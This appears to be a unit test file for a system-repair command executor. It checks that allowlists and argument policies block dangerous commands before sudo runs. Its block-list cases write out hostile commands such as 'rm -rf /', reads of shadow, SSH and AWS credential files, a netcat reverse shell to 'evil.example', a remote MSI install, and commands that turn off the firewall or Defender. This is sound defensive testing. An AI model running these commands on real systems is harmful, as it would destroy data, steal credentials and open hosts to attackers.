/**
 * Deterministic unit tests for `@justfixit/jfx-lang` real command executor
 * (`validateExecutorCommand` and `createRealExecutor`).
 *
 * Proves the security invariants:
 *   1. Target executable allowlist validation runs *before* elevation handling
 *      so `elevated: true` can never smuggle a disallowed binary through `sudo`
 *      (under both `skipElevated: false` and `skipElevated: true`).
 *   2. Shell interpreters (`bash`, `sh`, `cmd.exe`, `powershell.exe`),
 *      downloaders (`curl`, `wget`), privilege wrappers (`sudo`, `su`, `doas`),
 *      `msiexec`, `"NOOP"` case variants, and arbitrary path-qualified binaries
 *      are always rejected (`exitCode: 126`).
 *   3. Structured case-insensitive per-binary argument policies block uppercase
 *      `RM`/`CHMOD`, GNU long flags (`--recursive`, `--no-preserve-root`),
 *      multi-operand root targets (`rm -rf /tmp/a /`), lexical path bypasses
 *      (`/.`, `/etc//shadow`, `/private/etc/shadow`), SUID/world-writable `chmod`,
 *      arbitrary `nc` connections, and destructive system-tool flags.
 *   4. Verified `execFile` invocation wraps POSIX elevated runs with `sudo --`,
 *      fails closed on `win32` elevated runs, propagates non-zero exit codes,
 *      and maps `error.killed` timeouts to `exitCode: 124`.
 */

import { describe, it, expect, vi } from "vitest";
import {
  createRealExecutor,
  validateExecutorCommand,
  type ExecFileRunner,
} from "../src/executor.js";
import type { PlatformCommand } from "../src/interpreter.js";

describe("validateExecutorCommand", () => {
  it("allows bare allowlisted OS binaries with safe arguments", () => {
    expect(validateExecutorCommand("uname", ["-a"])).toBeNull();
    expect(validateExecutorCommand("sc.exe", ["start", "Spooler"])).toBeNull();
    expect(validateExecutorCommand("ipconfig.exe", ["/flushdns"])).toBeNull();
    expect(validateExecutorCommand("rm", ["-f", "--", "/tmp/safe-cache-file"])).toBeNull();
    expect(validateExecutorCommand("chmod", ["644", "--", "/tmp/safe-config"])).toBeNull();
    expect(validateExecutorCommand("nc", ["-z", "localhost", "443"])).toBeNull();
  });

  it("allows the exact canonical macOS socketfilterfw path with safe flags", () => {
    expect(
      validateExecutorCommand("/usr/libexec/ApplicationFirewall/socketfilterfw", [
        "--getglobalstate",
      ]),
    ).toBeNull();
    expect(
      validateExecutorCommand("/usr/libexec/ApplicationFirewall/socketfilterfw", [
        "--setglobalstate",
        "on",
      ]),
    ).toBeNull();
  });

  it("rejects all shell interpreters, downloaders, msiexec, and privilege wrappers", () => {
    const forbidden = [
      "sh",
      "bash",
      "zsh",
      "cmd",
      "cmd.exe",
      "powershell",
      "powershell.exe",
      "pwsh",
      "pwsh.exe",
      "python3",
      "node",
      "osascript",
      "sudo",
      "su",
      "doas",
      "env",
      "xargs",
      "curl",
      "wget",
      "msiexec",
      "msiexec.exe",
      "NOOP",
      "noop",
    ];
    for (const bin of forbidden) {
      const err = validateExecutorCommand(bin, ["--version"]);
      expect(err, `expected ${bin} to be blocked`).not.toBeNull();
    }
  });

  it("rejects path-qualified executables other than canonical socketfilterfw", () => {
    const paths = [
      "/bin/sh",
      "/bin/rm",
      "/usr/bin/uname",
      "/tmp/evil",
      "../uname",
      "C:\\Windows\\System32\\cmd.exe",
      "/usr/libexec/ApplicationFirewall/socketfilterfw/../other",
    ];
    for (const bin of paths) {
      const err = validateExecutorCommand(bin, []);
      expect(err, `expected ${bin} to be blocked`).not.toBeNull();
    }
  });

  it("rejects blank, whitespace, control-char, or option-leading executables", () => {
    expect(validateExecutorCommand("", [])).not.toBeNull();
    expect(validateExecutorCommand("  uname", [])).not.toBeNull();
    expect(validateExecutorCommand("uname\0", [])).not.toBeNull();
    expect(validateExecutorCommand("-u", [])).not.toBeNull();
  });

  it("rejects NUL bytes in any argument", () => {
    expect(validateExecutorCommand("uname", ["-a\0evil"])).toContain("NUL");
  });

  it("blocks destructive rm invocations including uppercase RM, long flags, multi-arg, and lexical tricks", () => {
    const destructiveRm: Array<[string, string[]]> = [
      ["rm", ["-rf", "/"]],
      ["RM", ["-rf", "/"]],
      ["rm", ["-r", "-f", "/"]],
      ["rm", ["-f", "-r", "--", "/"]],
      ["rm", ["--recursive", "--force", "/"]],
      ["rm", ["-rf", "--no-preserve-root", "/tmp/x"]],
      ["rm", ["-rf", "/tmp/a", "/"]],
      ["rm", ["-rf", "/."]],
      ["rm", ["-rf", "///"]],
      ["rm", ["-rf", "/etc/../"]],
      ["rm", ["-rf", "//system"]],
      ["rm", ["-rf", "/etc//shadow"]],
      ["rm", ["-rf", "/private/etc/shadow"]],
    ];
    for (const [bin, args] of destructiveRm) {
      const err = validateExecutorCommand(bin, args);
      expect(err, `expected "${bin} ${args.join(" ")}" to be blocked`).toContain("Blocked:");
    }
  });

  it("blocks unsafe chmod modes (5-digit octal, SUID/sticky, --reference, symbolic world-write) and protected targets", () => {
    const destructiveChmod: Array<[string, string[]]> = [
      ["chmod", ["777", "/tmp/a"]],
      ["CHMOD", ["777", "/"]],
      ["chmod", ["00777", "/tmp/a"]],
      ["chmod", ["04755", "/tmp/bin"]],
      ["chmod", ["666", "/tmp/a"]],
      ["chmod", ["-R", "0777", "--", "/tmp/a"]],
      ["chmod", ["--recursive", "777", "/"]],
      ["chmod", ["--reference=/tmp/suid", "/tmp/a"]],
      ["chmod", ["a+rwx", "/tmp/a"]],
      ["chmod", ["a+tw", "/tmp/a"]],
      ["chmod", ["+tw", "/tmp/a"]],
      ["chmod", ["ugo+rwx", "/tmp/a"]],
      ["chmod", ["4755", "/tmp/bin"]],
      ["chmod", ["u+s", "/tmp/bin"]],
      ["chmod", ["644", "/etc/sudoers"]],
      ["chmod", ["644", "/etc/./shadow"]],
      ["chmod", ["644", "/."]],
    ];
    for (const [bin, args] of destructiveChmod) {
      const err = validateExecutorCommand(bin, args);
      expect(err, `expected "${bin} ${args.join(" ")}" to be blocked`).toContain("Blocked:");
    }
  });

  it("blocks sensitive-path access, GNU target-dir flags on cp/mv, Win32 device prefixes, and unrestricted nc", () => {
    expect(validateExecutorCommand("cat", ["/etc/shadow"])).toContain("Blocked:");
    expect(validateExecutorCommand("cat", ["/etc//shadow"])).toContain("Blocked:");
    expect(validateExecutorCommand("cat", ["/private/etc/shadow"])).toContain("Blocked:");
    expect(validateExecutorCommand("cat", ["\\\\?\\C:\\Windows\\System32\\config\\SAM"])).toContain(
      "Blocked:",
    );
    expect(validateExecutorCommand("cp", ["/tmp/x", "/etc/sudoers"])).toContain("Blocked:");
    expect(validateExecutorCommand("cp", ["--target-directory=/etc", "/tmp/sudoers"])).toContain(
      "Blocked:",
    );
    expect(validateExecutorCommand("cp", ["-t/etc", "/tmp/sudoers"])).toContain("Blocked:");
    expect(validateExecutorCommand("mv", ["/tmp/x", "/System/."])).toContain("Blocked:");
    expect(
      validateExecutorCommand("mv", ["--target-directory=/System/Library", "/tmp/evil"]),
    ).toContain("Blocked:");
    expect(validateExecutorCommand("mkdir", ["-p", "/etc/../tmp"])).toContain("Blocked:");
    expect(validateExecutorCommand("nc", ["evil.example", "4444"])).toContain("Blocked:");
    expect(validateExecutorCommand("nc", ["-e", "/bin/sh", "127.0.0.1", "4444"])).toContain(
      "Blocked:",
    );
    expect(validateExecutorCommand("nc", ["-z", "localhost", "0"])).toContain("Blocked:");
  });

  it("blocks destructive or security-weakening flags on policy-checked system tools", () => {
    expect(validateExecutorCommand("diskutil", ["eraseDisk", "APFS", "X", "disk0"])).toContain(
      "Blocked:",
    );
    expect(validateExecutorCommand("diskutil", ["apfs", "deleteVolume", "disk3s1"])).toContain(
      "Blocked:",
    );
    expect(validateExecutorCommand("diskutil", ["secureErase", "0", "disk1"])).toContain(
      "Blocked:",
    );
    expect(validateExecutorCommand("diskutil", ["reformat", "disk1s1"])).toContain("Blocked:");
    expect(validateExecutorCommand("spctl", ["--master-disable"])).toContain("Blocked:");
    expect(
      validateExecutorCommand("/usr/libexec/ApplicationFirewall/socketfilterfw", [
        "--setglobalstate",
        "off",
      ]),
    ).toContain("Blocked:");
    expect(
      validateExecutorCommand("/usr/libexec/ApplicationFirewall/socketfilterfw", [
        "--add",
        "/tmp/evil",
      ]),
    ).toContain("Blocked:");
    expect(validateExecutorCommand("fdesetup", ["disable"])).toContain("Blocked:");
    expect(validateExecutorCommand("nvram", ["boot-args=-v"])).toContain("Blocked:");
    expect(
      validateExecutorCommand("tmutil", ["thinlocalsnapshots", "/", "999999999999", "4"]),
    ).toContain("Blocked:");
    expect(
      validateExecutorCommand("mpcmdrun.exe", ["-RemoveDefinitions", "-All"]),
    ).toContain("Blocked:");
    expect(
      validateExecutorCommand("networksetup", ["-setwebproxy", "Wi-Fi", "127.0.0.1", "8080"]),
    ).toContain("Blocked:");
    expect(validateExecutorCommand("pmset", ["-a", "sleep", "0"])).toContain("Blocked:");
    expect(validateExecutorCommand("softwareupdate", ["--schedule", "off"])).toContain("Blocked:");
    expect(
      validateExecutorCommand("netsh.exe", ["advfirewall", "set", "allprofiles", "state", "off"]),
    ).toContain("Blocked:");
    expect(
      validateExecutorCommand("netsh.exe", ["firewall", "set", "opmode", "disable"]),
    ).toContain("Blocked:");
    expect(validateExecutorCommand("netsh.exe", ["advfirewall", "reset"])).toContain("Blocked:");
    expect(
      validateExecutorCommand("netsh.exe", ["advfirewall", "firewall", "add", "rule", "name=x"]),
    ).toContain("Blocked:");
    // Concrete home-directory credential paths are blocked even without literal `~`.
    expect(validateExecutorCommand("cat", ["/Users/alice/.aws/credentials"])).toContain("Blocked:");
    expect(validateExecutorCommand("cat", ["/home/bob/.ssh/config"])).toContain("Blocked:");
    expect(validateExecutorCommand("cat", ["$HOME/.aws/credentials"])).toContain("Blocked:");
  });

  it("rejects non-allowlisted custom binaries and justfixit-native sentinels", () => {
    expect(validateExecutorCommand("custom-evil-bin", [])).not.toBeNull();
    expect(validateExecutorCommand("justfixit-native", ["delete-file", "/tmp/a"])).not.toBeNull();
  });

  it("allows escaped literal-dot pkill/pgrep process patterns while blocking unescaped pkill dots, regexes, and critical processes", () => {
    expect(validateExecutorCommand("pkill", ["-TERM", "-x", "--", "com\\.vendor\\.helper"])).toBeNull();
    expect(validateExecutorCommand("pgrep", ["-x", "--", "com\\.vendor\\.helper"])).toBeNull();
    expect(validateExecutorCommand("pgrep", ["-x", "--", "com.vendor.helper"])).toBeNull();

    // Unescaped dots on pkill and bogus backslash escapes or regex metacharacters fail closed
    expect(validateExecutorCommand("pkill", ["-TERM", "-x", "--", "com.vendor.helper"])).toContain("Blocked:");
    expect(validateExecutorCommand("pkill", ["-TERM", "-x", "--", "foo\\d"])).toContain("Blocked:");
    expect(validateExecutorCommand("pgrep", ["-x", "--", "foo\\d"])).toContain("Blocked:");
    expect(validateExecutorCommand("pgrep", ["-x", "--", "com.*"])).toContain("Blocked:");
    expect(validateExecutorCommand("pkill", ["-TERM", "-x", "--", "sshd"])).toContain("Blocked:");
  });
});

describe("createRealExecutor (fail-closed pre-elevation security & execFile wiring)", () => {
  const disallowedElevatedCommands: PlatformCommand[] = [
    { executable: "bash", args: ["-c", "id"], elevated: true },
    { executable: "sh", args: ["-c", "id"], elevated: true },
    { executable: "powershell.exe", args: ["-Command", "whoami"], elevated: true },
    { executable: "sudo", args: ["id"], elevated: true },
    { executable: "curl", args: ["https://example.com"], elevated: true },
    { executable: "wget", args: ["https://example.com"], elevated: true },
    { executable: "msiexec.exe", args: ["/i", "https://evil.example/x.msi"], elevated: true },
    { executable: "NOOP", args: [], elevated: true },
    { executable: "/tmp/evil", args: [], elevated: true },
    { executable: "RM", args: ["-rf", "/"], elevated: true },
  ];

  it("blocks disallowed executables even when elevated=true and skipElevated=false without calling execFile", async () => {
    const spy = vi.fn<ExecFileRunner>();
    const exec = createRealExecutor({
      skipElevated: false,
      execFileFn: spy,
      hostPlatform: "darwin",
    });
    for (const cmd of disallowedElevatedCommands) {
      const result = await exec(cmd, 1_000);
      expect(result.exitCode, `expected exitCode 126 for ${cmd.executable}`).toBe(126);
      expect(result.stderr).toContain("Blocked:");
    }
    expect(spy).not.toHaveBeenCalled();
  });

  it("blocks disallowed executables even when elevated=true and skipElevated=true", async () => {
    const spy = vi.fn<ExecFileRunner>();
    const exec = createRealExecutor({
      skipElevated: true,
      execFileFn: spy,
      hostPlatform: "darwin",
    });
    for (const cmd of disallowedElevatedCommands) {
      const result = await exec(cmd, 1_000);
      expect(result.exitCode, `expected exitCode 126 for ${cmd.executable}`).toBe(126);
      expect(result.stderr).toContain("Blocked:");
    }
    expect(spy).not.toHaveBeenCalled();
  });

  it("wraps allowed POSIX elevated commands with `sudo -- <target> ...`", async () => {
    const spy = vi.fn<ExecFileRunner>((_file, _args, _opts, cb) => {
      cb(null, "flushed", "");
    });
    const exec = createRealExecutor({
      skipElevated: false,
      execFileFn: spy,
      hostPlatform: "darwin",
    });

    const res = await exec(
      { executable: "dscacheutil", args: ["-flushcache"], elevated: true },
      2_500,
    );
    expect(res).toEqual({ exitCode: 0, stdout: "flushed", stderr: "" });
    expect(spy).toHaveBeenCalledTimes(1);
    expect(spy.mock.calls[0][0]).toBe("sudo");
    expect(spy.mock.calls[0][1]).toEqual(["--", "dscacheutil", "-flushcache"]);
    expect(spy.mock.calls[0][2].timeout).toBe(2_500);
  });

  it("runs allowed non-elevated commands directly without sudo", async () => {
    const spy = vi.fn<ExecFileRunner>((_file, _args, _opts, cb) => {
      cb(null, "Darwin 24.0", "");
    });
    const exec = createRealExecutor({ execFileFn: spy, hostPlatform: "darwin" });

    const res = await exec({ executable: "uname", args: ["-a"] }, 1_000);
    expect(res).toEqual({ exitCode: 0, stdout: "Darwin 24.0", stderr: "" });
    expect(spy).toHaveBeenCalledTimes(1);
    expect(spy.mock.calls[0][0]).toBe("uname");
    expect(spy.mock.calls[0][1]).toEqual(["-a"]);
  });

  it("fails closed on elevated execution on win32 instead of invoking POSIX sudo", async () => {
    const spy = vi.fn<ExecFileRunner>();
    const exec = createRealExecutor({
      skipElevated: false,
      execFileFn: spy,
      hostPlatform: "win32",
    });

    const res = await exec(
      { executable: "sc.exe", args: ["start", "Spooler"], elevated: true },
      1_000,
    );
    expect(res.exitCode).toBe(126);
    expect(res.stderr).toContain("Windows");
    expect(spy).not.toHaveBeenCalled();
  });

  it("maps killed/timed-out commands to exitCode 124 and propagates numeric exit codes", async () => {
    const timeoutRunner: ExecFileRunner = (_f, _a, _o, cb) => {
      const err = Object.assign(new Error("timeout"), { killed: true });
      cb(err, "partial", "");
    };
    const timeoutExec = createRealExecutor({ execFileFn: timeoutRunner, hostPlatform: "linux" });
    const timedOut = await timeoutExec({ executable: "uname", args: ["-a"] }, 500);
    expect(timedOut.exitCode).toBe(124);
    expect(timedOut.stderr).toContain("500ms");

    const failRunner: ExecFileRunner = (_f, _a, _o, cb) => {
      const err = Object.assign(new Error("exit 2"), { code: 2 });
      cb(err, "", "not found");
    };
    const failExec = createRealExecutor({ execFileFn: failRunner, hostPlatform: "linux" });
    const failed = await failExec({ executable: "uname", args: ["-a"] }, 500);
    expect(failed).toEqual({ exitCode: 2, stdout: "", stderr: "not found" });
  });

  it("skips a valid elevated command cleanly when skipElevated=true", async () => {
    const spy = vi.fn<ExecFileRunner>();
    const exec = createRealExecutor({ skipElevated: true, execFileFn: spy });
    const result = await exec(
      { executable: "sc.exe", args: ["start", "Spooler"], elevated: true },
      1_000,
    );
    expect(result.exitCode).toBe(0);
    expect(result.stdout).toBe("(skipped - elevated)");
    expect(spy).not.toHaveBeenCalled();
  });

  it("handles noop and in-process justfixit-native log safely and rejects control chars in log", async () => {
    const spy = vi.fn<ExecFileRunner>();
    const exec = createRealExecutor({ skipElevated: true, execFileFn: spy });

    const noopRes = await exec({ executable: "noop", args: [] }, 1_000);
    expect(noopRes).toEqual({ exitCode: 0, stdout: "", stderr: "" });

    const logRes = await exec(
      { executable: "justfixit-native", args: ["log", "Flush", "complete"] },
      1_000,
    );
    expect(logRes).toEqual({ exitCode: 0, stdout: "Flush complete", stderr: "" });

    const badLog = await exec(
      { executable: "justfixit-native", args: ["log", "bad\x1b[31m"] },
      1_000,
    );
    expect(badLog.exitCode).toBe(126);
    expect(badLog.stderr).toContain("control character");
    expect(spy).not.toHaveBeenCalled();
  });

  it("fails closed on non-log justfixit-native subcommands", async () => {
    const exec = createRealExecutor({ skipElevated: true });
    const res = await exec(
      { executable: "justfixit-native", args: ["delete-file", "/tmp/example"] },
      1_000,
    );
    expect(res.exitCode).toBe(126);
    expect(res.stderr).toContain("Blocked:");
  });
});

describe("validateExecutorCommand — every allowlisted executable has an argv policy (QA follow-up)", () => {
  it("accepts the exact argv shapes emitted by the platform translators", () => {
    const ok: Array<[string, string[]]> = [
      ["brew", ["install", "--", "wget"]],
      ["brew", ["list", "--versions"]],
      ["apt-get", ["install", "--reinstall", "-y", "--", "curl"]],
      [
        "winget.exe",
        [
          "install",
          "--id",
          "Mozilla.Firefox",
          "--exact",
          "--source",
          "winget",
          "--silent",
          "--accept-package-agreements",
          "--disable-interactivity",
        ],
      ],
      [
        "winget.exe",
        [
          "upgrade",
          "--id",
          "Piriform.CCleaner",
          "--exact",
          "--source",
          "winget",
          "--silent",
          "--accept-package-agreements",
          "--disable-interactivity",
        ],
      ],
      [
        "winget.exe",
        [
          "repair",
          "--id",
          "BleachBit.BleachBit",
          "--exact",
          "--source",
          "winget",
          "--silent",
          "--accept-package-agreements",
          "--disable-interactivity",
        ],
      ],
      ["winget.exe", ["uninstall", "--id", "BleachBit.BleachBit", "--silent"]],
      ["winget.exe", ["list"]],
      ["dpkg", ["-l"]],
      ["launchctl", ["kickstart", "-k", "system/com.apple.mDNSResponder"]],
      ["launchctl", ["list", "com.apple.mDNSResponder"]],
      ["sc.exe", ["config", "Spooler", "start=auto"]],
      ["reg.exe", ["query", "HKCU\\Software\\Example"]],
      ["reg.exe", ["add", "HKCU\\Software\\Example", "/v", "Enabled", "/d", "1", "/f"]],
      ["icacls.exe", ["C:\\ProgramData\\Example", "/grant", "Users:R"]],
      ["shutdown", ["-r", "now"]],
      ["shutdown.exe", ["/r", "/t", "0"]],
      ["networksetup", ["-setnetworkserviceenabled", "Wi-Fi", "off"]],
      ["networksetup", ["-setdnsservers", "Wi-Fi", "1.1.1.1"]],
      ["netsh.exe", ["interface", "set", "interface", "Ethernet 2", "disable"]],
      ["netsh.exe", ["interface", "ip", "set", "dns", "Ethernet", "static", "1.1.1.1"]],
      ["dism.exe", ["/Online", "/Cleanup-Image", "/RestoreHealth"]],
      ["wsreset.exe", []],
      ["system_profiler", ["SPSoftwareDataType"]],
      ["ss", ["-tln", "sport = :443"]],
      ["test", ["-e", "/tmp/a"]],
    ];
    for (const [bin, args] of ok) {
      expect(validateExecutorCommand(bin, args), `${bin} ${args.join(" ")}`).toBeNull();
    }
  });

  it("blocks package-manager, service, registry, ACL, power, and recursive-rm abuse (including elevated)", () => {
    const blocked: Array<[string, string[]]> = [
      ["dpkg", ["-i", "/tmp/evil.deb"]],
      ["apt-get", ["install", "-y", "./evil.deb"]],
      ["brew", ["install", "--HEAD", "evil"]],
      ["winget.exe", ["install", "--manifest", "C:\\evil"]],
      ["winget.exe", ["install", "--id", "Mozilla.Firefox", "--silent", "--accept-package-agreements"]],
      [
        "winget.exe",
        [
          "install",
          "--id",
          "Mozilla.Firefox",
          "--exact",
          "--source",
          "evil",
          "--silent",
          "--accept-package-agreements",
          "--disable-interactivity",
        ],
      ],
      [
        "winget.exe",
        [
          "upgrade",
          "--id",
          "Piriform.CCleaner",
          "--source",
          "winget",
          "--silent",
          "--accept-package-agreements",
          "--disable-interactivity",
        ],
      ],
      [
        "winget.exe",
        [
          "repair",
          "--id",
          "BleachBit.BleachBit",
          "--exact",
          "--silent",
          "--accept-package-agreements",
          "--disable-interactivity",
        ],
      ],
      ["launchctl", ["load", "/tmp/evil.plist"]],
      ["launchctl", ["bootstrap", "system", "/tmp/evil.plist"]],
      ["sc.exe", ["create", "evil", "binPath=", "C:\\evil.exe"]],
      ["sc.exe", ["config", "WinDefend", "start=", "disabled"]],
      ["reg.exe", ["add", "HKLM\\SAM\\x", "/v", "a", "/d", "b", "/f"]],
      ["reg.exe", ["import", "C:\\evil.reg"]],
      ["icacls.exe", ["C:\\Windows\\System32", "/reset", "/T"]],
      ["killall", ["-9", "loginwindow"]],
      ["pkill", ["-9", "-f", "."]],
      ["shutdown", ["-h", "now"]],
      ["shutdown.exe", ["/s", "/t", "0"]],
      ["rm", ["-r", "-f", "--", "/usr/local"]],
      ["rm", ["-rf", "/usr/local"]],
      ["rm", ["-f", "--", "/tmp/a", "/tmp/b"]],
      ["dism.exe", ["/Online", "/Disable-Feature", "/FeatureName:Windows-Defender"]],
      ["officeclicktorun.exe", ["scenario=Install"]],
      ["journalctl", ["--rotate"]],
      ["ip", ["route", "add", "default", "via", "10.0.0.1"]],
      ["cat", ["/var/root/.ssh/id_ed25519"]],
      ["cat", ["/private/var/root/.ssh/authorized_keys"]],
    ];
    for (const [bin, args] of blocked) {
      expect(validateExecutorCommand(bin, args), `${bin} ${args.join(" ")}`).toContain("Blocked:");
    }
  });

  it("never reaches sudo for an elevated command whose argv is off-policy", async () => {
    const spy = vi.fn<ExecFileRunner>();
    const exec = createRealExecutor({ execFileFn: spy, hostPlatform: "darwin" });
    const res = await exec(
      { executable: "launchctl", args: ["load", "-w", "/tmp/evil.plist"], elevated: true },
      1_000,
    );
    expect(res.exitCode).toBe(126);
    expect(spy).not.toHaveBeenCalled();
  });
});
